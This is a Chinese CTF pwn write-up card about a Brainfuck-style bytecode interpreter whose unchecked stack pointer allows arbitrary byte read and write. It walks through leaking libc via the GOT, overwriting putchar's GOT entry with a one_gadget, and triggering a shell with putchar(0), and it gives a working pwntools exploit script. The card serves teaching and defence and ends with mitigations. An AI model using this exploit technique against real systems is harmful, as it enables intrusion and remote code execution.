---
id: ctf-pwn-bytecode-interpreter-stackptr-unbounded-got-leak-onegadget-eax0
title: 类 Brainfuck 字节码解释器栈指针无边界检查：任意字节读写 GOT 泄 libc，改 putchar GOT 为 one_gadget 后 putchar(0) 令 eax=0 触发
type: scenario
domain: ctf
path: ctf/pwn
technique: bytecode-interpreter-stackptr-unbounded-got-onegadget-eax0
tags:
- pwn
- ctf
- vm
- interpreter
- bytecode
- arbitrary-rw
- got-hijack
- one-gadget
- no-pie
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1349
  verified_at: '2026-12-17T07:28:13+08:00'
  notes: 已对照原文与反编译代码核对：6 条单字节指令 a/s/d/u/g/p、stack_ptr 指向 BSS 虚拟栈且 d/u 无边界检查、exp 中 d*(0x60-3)+pd*4+g+gd*4+回移 u+p 的字节码、泄 __isoc99_scanf GOT 算 libc 基址、one_gadget 0x6729f（备选 0x5fbc5）、putchar(0) 令 eax=0 触发，均与原文一致；无 CVE，原文未给组件版本，未设 affected_versions。
url: /docs/ctf/pwn/ctf-pwn-bytecode-interpreter-stackptr-unbounded-got-leak-onegadget-eax0/
draft: false
kb_aliases:
- 字节码解释器指针越界任意读写
- BF 类解释器 stack_ptr 无检查
- putchar GOT one_gadget
- eax=0 one_gadget putchar
- interpreter stack_ptr arbitrary rw
---

## 一句话结论

6 条单字节指令的类 Brainfuck 解释器把虚拟栈和 `stack_ptr` 放在 BSS，解释执行时对 `stack_ptr` 不做任何范围检查：`d/u` 可把数据指针移动到进程任意地址，`p`（putchar）逐字节泄露 GOT 里的 libc 地址，`g`（getchar）逐字节改写 GOT；把 `putchar` GOT 换成 `eax=0` 约束的 one_gadget，再把指针指回全 0 的虚拟栈执行 `p`（`putchar(0)` 使 `eax=0`）即可触发 one_gadget 拿 shell。

## 原理

- **解释器模型**：`execCode(s)` 对输入字节码逐字节调用 `proceedOpertaion`；`stack_ptr` 指向 BSS 上的虚拟栈，`stack_ptr[0]` 是当前数据指针。指令：`a` 自增当前字节、`s` 自减当前字节、`d` 指针减 1、`u` 指针加 1、`g` 从 getchar 读一字节写入当前地址、`p` 对当前地址调 putchar。
- **漏洞**：正常语义下数据指针只应在虚拟栈内移动，但代码对 `stack_ptr[0]` 的加减没有任何边界检查；又因 **No PIE**，虚拟栈/GOT 都是固定地址，初始指针已知，`d/u` 可以把它精确移到任意地址，于是 `p`/`g` 变成任意字节读/写（每字节一步，配合 `a/s` 可改值）。
- **泄 libc**：把指针移到 `__isoc99_scanf` 的 GOT 项，连续 `p` 打印 4 字节，得 libc 基址（`libc.address = u32(leak) - libc.symbols['__isoc99_scanf']`，i386 小端按反序拼回）。
- **改 GOT**：把指针移到 `putchar` GOT，用 `g` 逐字节写入 `libc.address + one_gadget` 的 4 字节。
- **eax=0 触发**：`p` 调用 `putchar((char)*stack_ptr[0])`，putchar 的返回值（写入的字符）留在 `eax`。指针移回虚拟栈上值为 0 的字节再执行 `p`，即 `putchar(0)` → 返回 0 → `eax=0`，正好满足 one_gadget（原文用 `0x6729f`，备选 `0x5fbc5`）的约束，GOT 已被改向 one_gadget 因而直接拿 shell。
- **为什么不是直接传 "/bin/sh"**：`p` 只能传一个 `char` 参数，不能传字符串指针；但可以借它控制 `eax`，所以选 `eax==0` 的 one_gadget。

## 触发条件

- 自定义字节码/VM 解释器把指针/栈放在可写全局区且对指针移动无越界检查。
- 目标未开 PIE（或已泄露基址），可通过指针运算到达 GOT。
- 存在可调用的 libc 输出/输入函数作为泄漏与写入口（如 putchar/getchar），且 GOT 可写（Partial RELRO）。

## 利用步骤

1. 逆出解释器指令表与初始 `stack_ptr`，确认 `d/u` 对数据指针的增减无检查、二进制 No PIE。
2. 构造字节码：`d` 若干步把指针移到 `__isoc99_scanf` GOT，`p` 逐字节打印（低位/高位顺序按 `pd` 往复），读回 4 字节算 libc 基址。
3. 再用 `g` 把 `libc + one_gadget` 写入 `putchar` GOT（先移到目标地址起始，逐字节 `g` + 移动）。
4. 用 `u` 把指针移回全 0 的虚拟栈位置，执行 `p`：`putchar(0)` 返回 0 使 `eax=0`，跳入 one_gadget。

## PoC

```python
from pwn import *
code = ELF("./es", checksec=False)
libc = ELF("./libc.so")
con = remote("target", 9999)

con.sendlineafter("Login: ", "admin")
con.sendlineafter("Password: ", "password")

# 原文 exp：d 步进到 GOT，pd*4 倒序泄露 4 字节(scanf GOT)，g 逐字节写 putchar GOT，再 u 回栈后 p 触发
bc = "d" * (0x60 - 3) + "pd" * 4 + "g" + "gd" * 4
bc += bc.count("d") * "u"
bc += "p"
con.sendafter("here: ", bc)

data = b"".join(con.recv(1) for _ in range(4))
libc.address = u32(data[::-1]) - libc.symbols["__isoc99_scanf"]
one_gadget = 0x6729f
con.send(p32(libc.address + one_gadget)[::-1])
con.interactive()
```

## 变体与关联

- 变体：同一“解释器指针不受限”思路的其他 VM 卡见 [[ctf-pwn-custom-vm-opcode-native-memory-got-restart-onegadget]]、[[ctf-pwn-vmpwn-easyvm-oob-write-malloc-hook-onegadget]]、[[ctf-pwn-vm-index-only-check-raw-address-realloc-residue-leak-freehook]] 等；本卡特点是 6 条 BF 式单字节指令、BSS 虚拟栈、`p` 既做泄露又做 `eax=0` 触发。
- 关联：GOT 覆盖与 one_gadget 约束的通用卡见 [[binary-pwn-format-string-got-hijack]]。

## 检测与防御

- 解释器/VM 对数据指针做上下界检查（限定在虚拟栈区间），越界指令直接中止；指针用整数偏移而非裸指针，并在每次访问时重新校验。
- 二进制开启 PIE + Full RELRO 使 GOT 不可写且地址不可预测；对 one_gadget 类约束（eax=0 等）可在高版本 libc/编译选项层面减少可利用面。
